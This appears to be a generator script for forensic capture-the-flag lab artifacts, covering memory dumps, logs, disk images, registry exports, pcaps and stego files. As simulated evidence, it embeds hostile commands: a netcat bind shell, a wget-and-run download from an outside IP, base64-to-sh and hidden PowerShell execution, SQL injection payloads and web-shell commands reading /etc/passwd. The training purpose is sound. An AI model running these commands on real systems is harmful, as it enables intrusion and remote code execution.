"""Create the forensic artifacts for each lab challenge in public/NN/ (deterministic: fixed seeds and dates)."""
import base64
import gzip
import io
import os
import random
import sqlite3
import subprocess
import zipfile
from pathlib import Path

from PIL import Image, ImageDraw


def picture(w=320, h=200, seed=1):
    r = random.Random(seed)
    img = Image.new("RGB", (w, h), (r.randrange(60, 200), r.randrange(60, 200), r.randrange(60, 200)))
    d = ImageDraw.Draw(img)
    for _ in range(25):
        x, y = r.randrange(w), r.randrange(h)
        d.ellipse([x, y, x + r.randrange(10, 60), y + r.randrange(10, 60)], fill=tuple(r.randrange(256) for _ in range(3)))
    return img


def zip_bytes(name, data, date=(2026, 3, 14, 9, 26, 0)):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        info = zipfile.ZipInfo(name, date_time=date)
        info.compress_type = zipfile.ZIP_DEFLATED            # compressed: the flag is not visible to `strings`
        z.writestr(info, data)
    return buf.getvalue()


def g01(flag, out):
    data = bytearray(zip_bytes("notes/flag.txt", f"Recovered evidence note\n{flag}\n"))
    data[:4] = b"\x00\x00\x00\x00"                         # wiped local-header magic (PK\x03\x04)
    eocd = data.rfind(b"PK\x05\x06")
    data[eocd:eocd + 4] = b"\x00\x00\x00\x00"              # and the end-of-central-directory signature
    (out / "evidence.dat").write_bytes(bytes(data))


def g02(flag, out):
    img = picture(seed=2)
    exif = Image.Exif()
    exif[0x010F] = "LabCam"                                # Make
    exif[0x0110] = "LC-2026"                               # Model
    exif[0x013B] = "Field team"                            # Artist
    exif[0x010E] = "Harbour survey photo 17"               # ImageDescription
    exif[0x9286] = b"ASCII\x00\x00\x00" + flag.encode()     # UserComment (Exif IFD)
    exif[0x0132] = "2026:03:14 09:26:53"                   # DateTime
    img.save(out / "photo.jpg", "JPEG", quality=90, exif=exif)


def g03(flag, out):
    img = picture(seed=3).convert("RGB")
    bits = "".join(f"{b:08b}" for b in (flag + "\x00").encode())
    px = img.load()
    w, h = img.size
    for i, bit in enumerate(bits):                         # red channel LSB, row by row
        x, y = i % w, i // w
        r, g, b = px[x, y]
        px[x, y] = ((r & ~1) | int(bit), g, b)
    img.save(out / "holiday.png")


def g04(flag, out):
    buf = io.BytesIO()
    picture(seed=4).save(buf, "JPEG", quality=85)
    (out / "cat.jpg").write_bytes(buf.getvalue() + zip_bytes("secret/flag.txt", flag + "\n"))


def _tcp_session(cport, sport, client, server, request, response, seq_c=1000, seq_s=5000):
    from scapy.all import IP, TCP, Raw
    c, s = IP(src=client, dst=server), IP(src=server, dst=client)
    pk = [c / TCP(sport=cport, dport=sport, flags="S", seq=seq_c),
          s / TCP(sport=sport, dport=cport, flags="SA", seq=seq_s, ack=seq_c + 1),
          c / TCP(sport=cport, dport=sport, flags="A", seq=seq_c + 1, ack=seq_s + 1),
          c / TCP(sport=cport, dport=sport, flags="PA", seq=seq_c + 1, ack=seq_s + 1) / Raw(request)]
    sc = seq_s + 1
    for i in range(0, len(response), 1200):                # split the response over several segments
        chunk = response[i:i + 1200]
        pk.append(s / TCP(sport=sport, dport=cport, flags="PA", seq=sc, ack=seq_c + 1 + len(request)) / Raw(chunk))
        sc += len(chunk)
    pk += [c / TCP(sport=cport, dport=sport, flags="FA", seq=seq_c + 1 + len(request), ack=sc),
           s / TCP(sport=sport, dport=cport, flags="FA", seq=sc, ack=seq_c + 2 + len(request))]
    return pk


def g05(flag, out):
    from scapy.all import wrpcap
    r = random.Random(5)
    pkts = []
    pages = {"/": b"<html><body><h1>Intranet</h1><a href='/reports/q1.html'>Q1</a></body></html>",
             "/reports/q1.html": b"<html><body>Quarterly report: nothing to see.</body></html>"}
    port = 40000
    for path, body in pages.items():
        req = f"GET {path} HTTP/1.1\r\nHost: intranet.lab\r\nUser-Agent: curl/8.5\r\n\r\n".encode()
        resp = b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body
        pkts += _tcp_session(port, 80, "10.0.0.23", "10.0.0.5", req, resp, r.randrange(10**6), r.randrange(10**6))
        port += 1
    rows = "".join(f"row {i:04d};account={r.randrange(10**6):06d};balance={r.randrange(10**5)}\n" for i in range(120))
    secret = gzip.compress(("CONFIDENTIAL backup\n" + flag + "\n" + rows).encode(), mtime=0)   # compressible text -> Huffman-coded
    req = b"GET /backup/secret.txt.gz HTTP/1.1\r\nHost: intranet.lab\r\nUser-Agent: python-requests/2.32\r\n\r\n"
    resp = (b"HTTP/1.1 200 OK\r\nContent-Type: application/gzip\r\nContent-Length: " + str(len(secret)).encode() + b"\r\n\r\n" + secret)
    pkts += _tcp_session(port, 80, "10.0.0.66", "10.0.0.5", req, resp, r.randrange(10**6), r.randrange(10**6))
    for i, p in enumerate(pkts):
        p.time = 1773480000 + i * 0.05
    wrpcap(str(out / "traffic.pcap"), pkts)


def g06(flag, out):
    from scapy.all import IP, UDP, DNS, DNSQR, wrpcap
    r = random.Random(6)
    hexed = flag.encode().hex()
    chunks = [hexed[i:i + 16] for i in range(0, len(hexed), 16)]
    names = [f"www.example.com", "updates.vendor.lab", "mail.lab"]
    pkts = []
    for i, ch in enumerate(chunks):
        for _ in range(r.randrange(1, 3)):
            pkts.append(IP(src="10.0.0.12", dst="10.0.0.53") / UDP(sport=r.randrange(20000, 60000), dport=53) /
                        DNS(rd=1, qd=DNSQR(qname=r.choice(names))))
        pkts.append(IP(src="10.0.0.99", dst="10.0.0.53") / UDP(sport=r.randrange(20000, 60000), dport=53) /
                    DNS(rd=1, qd=DNSQR(qname=f"{i:02d}-{ch}.x.badcdn.lab", qtype="TXT")))
    for i, p in enumerate(pkts):
        p.time = 1773480000 + i * 0.7
    wrpcap(str(out / "dns.pcap"), pkts)


WORDS = ["password", "letmein", "dragon", "monkey", "sunshine", "princess", "football", "shadow", "master", "qwerty123",
         "iloveyou", "trustno1", "baseball", "superman", "michael", "angkorwat", "batman", "welcome1", "hello123", "starwars"]


def g07(flag, out):
    (out / "wordlist.txt").write_text("\n".join(WORDS) + "\n")
    src = out / "flag.txt"
    src.write_text(flag + "\n")
    subprocess.run(["zip", "-q", "-j", "-P", "angkorwat", str(out / "backup.zip"), str(src)], check=True)
    src.unlink()


def g08(flag, out):
    db = out / "History"
    con = sqlite3.connect(db)
    con.executescript("""
        CREATE TABLE urls(id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER, last_visit_time INTEGER);
        CREATE TABLE visits(id INTEGER PRIMARY KEY, url INTEGER, visit_time INTEGER, transition INTEGER);
    """)
    token = base64.urlsafe_b64encode(flag.encode()).decode().rstrip("=")
    rows = [("https://www.google.com/search?q=how+to+hide+files", "how to hide files - Google Search", 1),
            ("https://news.lab/today", "Today's news", 3),
            (f"https://paste.lab/view?id=7f3a&note={token}", "Paste 7f3a", 1),
            ("https://mail.lab/inbox", "Inbox", 9)]
    base = 13416000000000000                                # Chrome time: microseconds since 1601-01-01
    for i, (u, t, c) in enumerate(rows, 1):
        con.execute("INSERT INTO urls VALUES (?,?,?,?,?)", (i, u, t, c, base + i * 60_000_000))
        con.execute("INSERT INTO visits VALUES (?,?,?,?)", (i, i, base + i * 60_000_000, 0))
    con.commit()
    con.close()


def g09(flag, out):
    r = random.Random(9)
    lines = []
    t = 0
    def ts():
        nonlocal t
        t += r.randrange(1, 40)
        return f"Mar 14 {9 + t // 3600:02d}:{t // 60 % 60:02d}:{t % 60:02d}"
    for _ in range(30):
        lines.append(f"{ts()} web01 sshd[{r.randrange(1000, 9999)}]: Accepted publickey for deploy from 10.0.0.{r.randrange(2, 20)} port {r.randrange(30000, 60000)} ssh2")
    for u in ["admin", "root", "test", "oracle", "ubuntu"] * 12:
        lines.append(f"{ts()} web01 sshd[{r.randrange(1000, 9999)}]: Failed password for {'invalid user ' if u in ('test', 'oracle') else ''}{u} from 203.0.113.77 port {r.randrange(30000, 60000)} ssh2")
    lines.append(f"{ts()} web01 sshd[4242]: Accepted password for ubuntu from 203.0.113.77 port 51515 ssh2")
    payload = base64.b64encode(f"echo {flag} > /tmp/.x".encode()).decode()
    lines.append(f"{ts()} web01 sudo:   ubuntu : TTY=pts/1 ; PWD=/home/ubuntu ; USER=root ; COMMAND=/bin/bash -c echo {payload} | base64 -d | sh")
    for _ in range(15):
        lines.append(f"{ts()} web01 CRON[{r.randrange(1000, 9999)}]: (root) CMD (run-parts /etc/cron.hourly)")
    (out / "auth.log").write_text("\n".join(lines) + "\n")


def g10(flag, out):
    repo = out / "repo"
    env = dict(os.environ, GIT_AUTHOR_NAME="Dev One", GIT_AUTHOR_EMAIL="dev1@lab.example", GIT_COMMITTER_NAME="Dev One",
               GIT_COMMITTER_EMAIL="dev1@lab.example", GIT_AUTHOR_DATE="2026-03-14T09:00:00", GIT_COMMITTER_DATE="2026-03-14T09:00:00")
    def git(*a):
        subprocess.run(["git", "-C", str(repo), *a], check=True, capture_output=True, env=env)
    repo.mkdir()
    git("init", "-q", "-b", "main")
    (repo / "app.py").write_text("print('hello')\n")
    git("add", "."); git("commit", "-q", "-m", "initial app")
    (repo / "config.env").write_text(f"DB_USER=app\nDB_PASS={flag}\n")
    git("add", "."); git("commit", "-q", "-m", "add config")
    (repo / "config.env").write_text("DB_USER=app\nDB_PASS=${DB_PASS}\n")
    git("add", "."); git("commit", "-q", "-m", "remove hard-coded password")
    (repo / "README.md").write_text("# App\n")
    git("add", "."); git("commit", "-q", "-m", "docs")


GENERATORS = {"01": g01, "02": g02, "03": g03, "04": g04, "05": g05, "06": g06, "07": g07, "08": g08, "09": g09, "10": g10}


# ---- types 11-21 (session 7) ----
import json
import shutil
import struct
import tempfile
import wave
import zlib
from datetime import datetime, timezone

EPOCH = int(datetime(2026, 3, 14, 0, 0, tzinfo=timezone.utc).timestamp())       # lab "incident day"


def _ext2(out_img, files, size_kb=8192, delete=(), dirs=None):
    """files: {path: (bytes, unix_time)}; dirs: {path: unix_time}; delete: paths removed after writing.
    Built with mke2fs + debugfs only (no mount, no root). E2FSPROGS_FAKE_TIME keeps it reproducible."""
    dirs = dirs or {}
    env = dict(os.environ, E2FSPROGS_FAKE_TIME=str(EPOCH))
    with open(out_img, "wb") as f:
        f.truncate(size_kb * 1024)
    subprocess.run(["mke2fs", "-q", "-t", "ext2", "-F", "-b", "1024", "-U", "6c616230-0000-4000-8000-000000000011",
                    "-L", "evidence", "-E", "root_owner=0:0", str(out_img)], check=True, env=env, capture_output=True)
    tmp = Path(tempfile.mkdtemp())
    cmds = []
    for d in sorted({str(Path(p).parent) for p in files} | set(dirs)):
        parts = Path(d).parts
        for i in range(1, len(parts) + 1):
            sub = "/".join(parts[:i])
            if sub and f"mkdir {sub}" not in cmds:
                cmds.append(f"mkdir {sub}")
    stamp = lambda t: datetime.fromtimestamp(t, timezone.utc).strftime("%Y%m%d%H%M%S")
    for i, (p, (data, t)) in enumerate(files.items()):
        src = tmp / f"f{i}"; src.write_bytes(data)
        cmds.append(f"write {src} {p}")
        cmds += [f"set_inode_field {p} {fld} {stamp(t)}" for fld in ("atime", "mtime", "ctime")]
    for d, t in dirs.items():
        cmds += [f"set_inode_field {d} {fld} {stamp(t)}" for fld in ("atime", "mtime", "ctime")]
    for p in delete:
        cmds.append(f"rm {p}")
    script = "\n".join(c for c in cmds if c) + "\n"
    subprocess.run(["debugfs", "-w", "-f", "-", str(out_img)], input=script.encode(), check=True, env=env, capture_output=True)
    shutil.rmtree(tmp)


def g11(flag, out):
    r = random.Random(11)
    mem = bytearray(8 * 1024 * 1024)
    for page in range(0, len(mem), 4096):                          # some pages of noise, most zero
        if r.random() < 0.35:
            mem[page:page + 4096] = bytes(r.randrange(256) for _ in range(4096))
    def put(off, data):
        mem[off:off + len(data)] = data
    put(0x10000, b"\0".join(s.encode() for s in ["/sbin/init splash", "/usr/sbin/sshd -D", "-bash", "python3 -m http.server 8000",
                                                  "nc -lvnp 4444 -e /bin/bash", "/usr/bin/vim notes.txt"]) + b"\0")
    put(0x2A3000, b"PWD=/home/analyst\0USER=analyst\0SHELL=/bin/bash\0HISTFILE=/dev/null\0")
    put(0x3B1200, b"wget http://203.0.113.50/x.sh -O /tmp/.x\nchmod +x /tmp/.x\n/tmp/.x\nhistory -c\n")
    put(0x4C4000, "C:\\Users\\victim\\Desktop\\passwords.xlsx\0".encode("utf-16-le"))
    put(0x5D2000, ("Clipboard: " + flag + "\0").encode("utf-16-le"))          # wide string: `strings` alone misses it
    put(0x6E0000, b"CTF{this_is_a_decoy_not_the_flag}\0")
    (out / "memdump.raw").write_bytes(bytes(mem))
    (out / "README.txt").write_text("memdump.raw: RAM capture of the suspect's workstation (8 MB excerpt).\n"
                                    "The user copied something to the clipboard right before the capture.\n")


def g12(flag, out):
    t = EPOCH + 9 * 3600
    files = {
        "home/maria/notes.txt": (b"Shopping: milk, bread\nCall the bank on Monday\n", t),
        "home/maria/.bash_history": (b"ls\ncd projects\nvim plan.txt\nrm -f secret/plan.txt\nhistory -c\n", t + 900),
        "home/maria/projects/todo.md": (b"# TODO\n- finish slides\n", t + 300),
        "home/maria/secret/plan.txt": (f"Meeting point: old harbour, 23:00\nCode word: {flag}\n".encode(), t + 600),
    }
    _ext2(out / "disk.img", files, delete=["home/maria/secret/plan.txt"],
          dirs={"home": t, "home/maria": t + 900, "home/maria/projects": t + 300, "home/maria/secret": t + 900})
    (out / "README.txt").write_text("disk.img: ext2 partition image of a USB stick. The owner says she 'never had any plan'.\n")


def g13(flag, out):
    rot13 = lambda s: s.translate(str.maketrans("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz",
                                                "NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm"))
    ua = "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\UserAssist\\{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}\\Count"
    progs = ["C:\\Windows\\System32\\notepad.exe", "C:\\Program Files\\Mozilla Firefox\\firefox.exe",
             f"C:\\Users\\victim\\Downloads\\{flag}.exe", "C:\\Windows\\System32\\cmd.exe"]
    count = lambda n: ",".join(f"{b:02x}" for b in struct.pack("<IIII", 0, n, 0, 0) + bytes(56))
    recent = ",".join(f"{b:02x}" for b in "invoice_march.pdf\0".encode("utf-16-le"))
    lines = ["Windows Registry Editor Version 5.00", "",
             "[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]",
             '"OneDrive"="\\"C:\\\\Users\\\\victim\\\\AppData\\\\Local\\\\Microsoft\\\\OneDrive\\\\OneDrive.exe\\" /background"',
             '"WinUpdateHelper"="C:\\\\Users\\\\victim\\\\AppData\\\\Roaming\\\\upd\\\\svch0st.exe"', "",
             "[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RecentDocs\\.pdf]",
             f'"0"=hex:{recent}', "",
             "[HKEY_CURRENT_USER\\Software\\Microsoft\\Internet Explorer\\TypedURLs]",
             '"url1"="http://203.0.113.50/invoice"', "", f"[{ua}]"]
    for i, p in enumerate(progs):
        name = rot13(p).replace("\\", "\\\\")
        lines.append(f'"{name}"=hex:{count(i + 1)}')
    (out / "NTUSER_export.reg").write_text("\r\n".join(lines) + "\r\n", encoding="utf-16")
    (out / "README.txt").write_text("NTUSER_export.reg: registry export (regedit, UTF-16) of the victim's user hive.\n"
                                    "Which program did the victim run from Downloads?\n")


def g14(flag, out):
    r = random.Random(14)
    enc = base64.b64encode(f"Write-Output '{flag}' | Out-File C:\\Users\\Public\\x.txt".encode("utf-16-le")).decode()
    ev = []
    def add(eid, t, channel, provider, data):
        tt = datetime.fromtimestamp(EPOCH + t, timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.0000000Z")
        dx = "".join(f'<Data Name="{k}">{v}</Data>' for k, v in data.items())
        ev.append(f'<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="{provider}"/>'
                  f'<EventID>{eid}</EventID><TimeCreated SystemTime="{tt}"/><EventRecordID>{len(ev) + 1000}</EventRecordID>'
                  f'<Channel>{channel}</Channel><Computer>WS-042.corp.lab</Computer></System><EventData>{dx}</EventData></Event>')
    t = 2 * 3600
    for _ in range(40):
        t += r.randrange(1, 4)
        add(4625, t, "Security", "Microsoft-Windows-Security-Auditing", {"TargetUserName": "Administrator", "LogonType": "10", "IpAddress": "198.51.100.23", "Status": "0xc000006d"})
    add(4624, t + 5, "Security", "Microsoft-Windows-Security-Auditing", {"TargetUserName": "Administrator", "LogonType": "10", "IpAddress": "198.51.100.23"})
    add(4720, t + 60, "Security", "Microsoft-Windows-Security-Auditing", {"TargetUserName": "svc_backup", "SubjectUserName": "Administrator"})
    add(4732, t + 65, "Security", "Microsoft-Windows-Security-Auditing", {"MemberName": "svc_backup", "TargetUserName": "Administrators"})
    add(7045, t + 120, "System", "Service Control Manager", {"ServiceName": "WinUpdateHelper", "ImagePath": "C:\\Users\\Public\\svch0st.exe", "StartType": "auto start"})
    add(4104, t + 180, "Microsoft-Windows-PowerShell/Operational", "Microsoft-Windows-PowerShell", {"MessageNumber": "1", "MessageTotal": "1", "ScriptBlockText": f"powershell.exe -nop -w hidden -enc {enc}"})
    add(1102, t + 240, "Security", "Microsoft-Windows-Eventlog", {"SubjectUserName": "Administrator"})
    for _ in range(25):                                        # normal noise
        add(4624, r.randrange(8 * 3600, 17 * 3600), "Security", "Microsoft-Windows-Security-Auditing", {"TargetUserName": "j.doe", "LogonType": "2", "IpAddress": "-"})
    ev.sort(key=lambda e: re.search(r'SystemTime="([^"]+)"', e).group(1))
    (out / "events.xml").write_text('<?xml version="1.0" encoding="utf-8"?>\n<Events>\n' + "\n".join(ev) + "\n</Events>\n")
    (out / "README.txt").write_text("events.xml: Security, System and PowerShell events exported with `wevtutil qe <log> /f:xml` from WS-042.\n")


def g15(flag, out):
    import email.message
    import email.policy
    att = io.BytesIO()
    with zipfile.ZipFile(att, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr(zipfile.ZipInfo("invoice_0314.txt", date_time=(2026, 3, 14, 7, 0, 0)), f"Payment reference: {flag}\n")
    m = email.message.EmailMessage(policy=email.policy.SMTP)
    for k, v in [("Return-Path", "<bounce-7731@mailer.micros0ft-security.example>"),
                 ("Received", "from mx2.corp.lab (mx2.corp.lab [10.0.0.25]) by mail.corp.lab with ESMTPS; Sat, 14 Mar 2026 07:12:03 +0000"),
                 ("Received", "from mailer.micros0ft-security.example (unknown [203.0.113.66]) by mx2.corp.lab with SMTP; Sat, 14 Mar 2026 07:12:01 +0000"),
                 ("Received", "from [192.168.56.10] (helo=attacker-pc) by mailer.micros0ft-security.example; Sat, 14 Mar 2026 07:11:58 +0000"),
                 ("Authentication-Results", "mx2.corp.lab; spf=fail (sender IP is 203.0.113.66) smtp.mailfrom=micros0ft-security.example; dkim=none; dmarc=fail"),
                 ("From", '"Microsoft Account Team" <security@micros0ft-security.example>'),
                 ("Reply-To", "billing-desk@freemail.example"), ("To", "maria@corp.lab"),
                 ("Subject", "Urgent: unpaid invoice - account suspension"), ("Date", "Sat, 14 Mar 2026 07:11:58 +0000"),
                 ("Message-ID", "<20260314071158.7731@attacker-pc>"), ("X-Mailer", "PHPMailer 6.1.4")]:
        m[k] = v
    m.set_content("Dear customer,\n\nyour account will be suspended in 24 hours. Open the attached invoice and pay immediately.\n\nMicrosoft Billing\n",
                  cte="quoted-printable")
    m.add_attachment(att.getvalue(), maintype="application", subtype="zip", filename="invoice_0314.zip")
    m.set_boundary("=_lab15_boundary_7731")                         # fixed: reproducible file
    (out / "suspicious.eml").write_bytes(m.as_bytes())


def g16(flag, out):
    import numpy as np
    from PIL import ImageFont
    key = b"BLUEWHALE"
    img = Image.new("L", (420, 60), 0)
    ImageDraw.Draw(img).text((5, 5), "KEY: " + key.decode(), fill=255, font=ImageFont.load_default(size=40))
    a = np.array(img)[::-1] > 128
    sr, dur = 44100, 8.0
    n = int(sr * dur / a.shape[1]); freqs = np.linspace(3000, 15000, a.shape[0]); win = np.hanning(n); parts = []
    for c in range(a.shape[1]):
        tt = (np.arange(n) + c * n) / sr; on = np.nonzero(a[:, c])[0]
        parts.append(np.sin(2 * np.pi * freqs[on][:, None] * tt).sum(0) * win if len(on) else np.zeros(n))
    x = np.concatenate(parts)
    x = x / np.abs(x).max() * 0.6 + np.random.default_rng(16).normal(0, 0.01, len(x))
    pcm = (x * 32767).astype("<i2")
    payload = bytes(c ^ key[i % len(key)] for i, c in enumerate(flag.encode() + b"\n"))
    bits = [(b >> (7 - j)) & 1 for b in payload for j in range(8)]                   # MSB first
    pcm[:len(bits)] = (pcm[:len(bits)] & ~1) | np.array(bits, dtype="<i2")
    with wave.open(str(out / "transmission.wav"), "wb") as w:
        w.setnchannels(1); w.setsampwidth(2); w.setframerate(sr); w.writeframes(pcm.tobytes())


def _pdf(objs, prev=None, start_off=0, size=None):
    """Serialise objects {num: bytes} as a PDF body + xref + trailer (classic, or incremental if prev is set)."""
    body, offs = b"", {}
    for num in sorted(objs):
        offs[num] = start_off + len(body)
        body += f"{num} 0 obj\n".encode() + objs[num] + b"\nendobj\n"
    xref_off = start_off + len(body)
    xref = b"xref\n"
    if prev is None:
        xref += f"0 {max(objs) + 1}\n0000000000 65535 f \n".encode() + b"".join(f"{offs[n]:010d} 00000 n \n".encode() for n in sorted(objs))
    else:
        for n in sorted(objs):
            xref += f"{n} 1\n{offs[n]:010d} 00000 n \n".encode()
    trailer = f"trailer\n<< /Size {size or max(objs) + 1} /Root 1 0 R".encode() + (f" /Prev {prev}".encode() if prev is not None else b"") + b" >>\n"
    return body + xref + trailer + f"startxref\n{xref_off}\n%%EOF\n".encode(), xref_off


def g17(flag, out):
    def content(text):
        s = f"BT /F1 14 Tf 72 720 Td ({text}) Tj ET".encode()
        z = zlib.compress(s)
        return f"<< /Length {len(z)} /Filter /FlateDecode >>\nstream\n".encode() + z + b"\nendstream"
    objs = {1: b"<< /Type /Catalog /Pages 2 0 R >>", 2: b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
            3: b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>",
            4: content(f"Draft Q1 report. Internal reference: {flag}"),
            5: b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
            6: b"<< /Producer (LabWriter 2.1) /Title (Q1 report) /Author (finance team) >>"}
    head = b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n"
    rev1, xref1 = _pdf(objs, start_off=len(head))
    doc = head + rev1
    rev2, _ = _pdf({4: content("Q1 report. All figures final. No internal references.")}, prev=xref1, start_off=len(doc), size=7)
    (out / "report.pdf").write_bytes(doc + rev2)


def g18(flag, out):
    from openpyxl import Workbook
    from openpyxl.styles import Font
    wb = Workbook()
    ws = wb.active; ws.title = "Summary"
    for i, (k, v) in enumerate([("Region", "Revenue"), ("North", 1200), ("South", 950), ("East", 1430)], 1):
        ws.cell(i, 1, k); ws.cell(i, 2, v)
    ws["D10"] = "nothing here"; ws["D10"].font = Font(color="FFFFFF")
    hidden = wb.create_sheet("cfg"); hidden.sheet_state = "veryHidden"
    hidden["A1"] = "export_token"; hidden["B1"] = base64.b64encode(flag.encode()).decode()
    wb.properties.creator = "a.kowalski"; wb.properties.lastModifiedBy = "x_operator"
    wb.properties.created = datetime(2026, 3, 1, 9, 0); wb.properties.modified = datetime(2026, 3, 14, 2, 17)
    wb.save(out / "quarterly.xlsx")
    _fix_zip_times(out / "quarterly.xlsx")


def _fix_zip_times(path):
    """Rewrite a ZIP with fixed member dates so the artifact is byte-for-byte reproducible."""
    src = zipfile.ZipFile(path); buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for info in src.infolist():
            ni = zipfile.ZipInfo(info.filename, date_time=(2026, 3, 14, 2, 17, 0)); ni.compress_type = zipfile.ZIP_DEFLATED
            z.writestr(ni, src.read(info.filename))
    src.close(); Path(path).write_bytes(buf.getvalue())


def g19(flag, out):
    from urllib.parse import quote
    r = random.Random(19)
    ua_ok = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36",
             "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 Safari/605.1.15"]
    lines, t = [], EPOCH + 8 * 3600
    def log(ip, method, path, status, size, ua, ref="-"):
        nonlocal t
        t += r.randrange(1, 30)
        ts = datetime.fromtimestamp(t, timezone.utc).strftime("%d/%b/%Y:%H:%M:%S +0000")
        lines.append(f'{ip} - - [{ts}] "{method} {path} HTTP/1.1" {status} {size} "{ref}" "{ua}"')
    pages = ["/", "/products", "/products?id=3", "/about", "/contact", "/static/app.css", "/static/logo.png"]
    for _ in range(80):
        log(f"192.0.2.{r.randrange(2, 90)}", "GET", r.choice(pages), 200, r.randrange(500, 9000), r.choice(ua_ok))
    atk, nikto = "203.0.113.99", "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000003)"
    for p in ["/admin", "/.git/HEAD", "/phpmyadmin/", "/backup.zip", "/wp-login.php", "/server-status"]:
        log(atk, "GET", p, 404, 162, nikto)
    sqlmap = "sqlmap/1.8.4#stable (https://sqlmap.org)"
    for inj in ["3'", "3 AND 1=1", "3 AND 1=2", "3 UNION ALL SELECT NULL,NULL,NULL-- -", "3 UNION ALL SELECT username,password,NULL FROM users-- -"]:
        log(atk, "GET", "/products?id=" + quote(inj), 200 if "UNION" in inj else 500, r.randrange(900, 4000), sqlmap)
    log(atk, "POST", "/admin/login", 302, 0, ua_ok[0])
    log(atk, "POST", "/admin/upload", 200, 54, ua_ok[0], "http://shop.lab/admin/")
    cmds = ["id", "uname -a", "cat /etc/passwd", f"echo {base64.b64encode(flag.encode()).decode()} | base64 -d > /dev/shm/.note", "rm -f /var/www/uploads/img_1337.php"]
    for c in cmds:
        log(atk, "GET", "/uploads/img_1337.php?c=" + quote(c), 200, r.randrange(40, 2000), ua_ok[0])
    for _ in range(30):
        log(f"192.0.2.{r.randrange(2, 90)}", "GET", r.choice(pages), 200, r.randrange(500, 9000), r.choice(ua_ok))
    (out / "access.log").write_text("\n".join(lines) + "\n")


def g20(flag, out):
    r = random.Random(20)
    recs, t = [], EPOCH + 1 * 3600
    def ev(name, src, ip, user, params=None, err=None, ua="aws-cli/2.15.30 Python/3.11.8 Linux/6.5.0"):
        nonlocal t
        t += r.randrange(5, 120)
        e = {"eventVersion": "1.09", "eventTime": datetime.fromtimestamp(t, timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
             "eventSource": src, "eventName": name, "awsRegion": "eu-west-1", "sourceIPAddress": ip, "userAgent": ua,
             "userIdentity": {"type": "IAMUser", "userName": user, "accessKeyId": "AKIALABEXAMPLE7Q2" if user == "ci-deploy" else "AKIALABEXAMPLE1A9"},
             "requestParameters": params, "responseElements": None, "eventID": f"{r.getrandbits(128):032x}"}
        if err:
            e["errorCode"] = err
        recs.append(e)
    for _ in range(30):
        ev(r.choice(["DescribeInstances", "GetObject", "PutObject", "ListBuckets"]), r.choice(["ec2.amazonaws.com", "s3.amazonaws.com"]), "10.20.0.15", "ci-deploy")
    bad = "198.51.100.77"
    ev("GetCallerIdentity", "sts.amazonaws.com", bad, "ci-deploy", ua="python-requests/2.31 Boto3/1.34")
    ev("ListUsers", "iam.amazonaws.com", bad, "ci-deploy", err="AccessDenied", ua="Boto3/1.34")
    ev("ListBuckets", "s3.amazonaws.com", bad, "ci-deploy", ua="Boto3/1.34")
    ev("GetObject", "s3.amazonaws.com", bad, "ci-deploy", {"bucketName": "corp-backups", "key": "db/2026-03-13.sql.gz"}, ua="Boto3/1.34")
    ev("UpdateFunctionConfiguration", "lambda.amazonaws.com", bad, "ci-deploy",
       {"functionName": "nightly-report", "environment": {"variables": {"REPORT_BUCKET": "corp-reports", "EXFIL_TOKEN": flag}}}, ua="Boto3/1.34")
    ev("StopLogging", "cloudtrail.amazonaws.com", bad, "ci-deploy", {"name": "org-trail"}, err="AccessDenied", ua="Boto3/1.34")
    for _ in range(10):
        ev(r.choice(["DescribeInstances", "GetObject"]), r.choice(["ec2.amazonaws.com", "s3.amazonaws.com"]), "10.20.0.15", "ci-deploy")
    (out / "cloudtrail.json").write_text(json.dumps({"Records": recs}, indent=1) + "\n")
    (out / "README.txt").write_text("cloudtrail.json: one day of CloudTrail for account 111122223333. The CI access key leaked in a public repo yesterday.\n")


def g21(flag, out):
    r = random.Random(21)
    pieces = [flag[i:i + 6] for i in range(0, len(flag), 6)]
    start = EPOCH + 2 * 3600 + 10 * 60                                  # 02:10 UTC
    files, used = {}, set()
    names = ["cache", "tmp", "lib", "spool", "run", "opt", "share", "log"]
    for i, p in enumerate(pieces):                                        # attacker: one piece per file, in time order
        while True:
            path = f"var/{r.choice(names)}/.{r.getrandbits(24):06x}"
            if path not in used:
                used.add(path); break
        files[path] = (f"{p}".encode(), start + 60 + i * 47 + r.randrange(0, 20))
    for _ in range(35):                                                   # normal activity across the day
        path = f"home/{r.choice(['alex', 'sam'])}/{r.choice(['docs', 'pics', 'work'])}/{r.getrandbits(32):08x}.txt"
        tt = EPOCH + r.choice([r.randrange(8 * 3600, 18 * 3600), r.randrange(0, 2 * 3600)])
        files[path] = (bytes(r.choice(b"abcdefghij ") for _ in range(r.randrange(20, 200))), tt)
    _ext2(out / "server.img", dict(sorted(files.items())))
    (out / "README.txt").write_text("server.img: ext2 image of a web server. The intruder was active on 2026-03-14 between 02:10 and 02:20 UTC\n"
                                    "and left small files behind. Put what they wrote in the order they wrote it.\n")


import re  # noqa: E402  (used by g14)

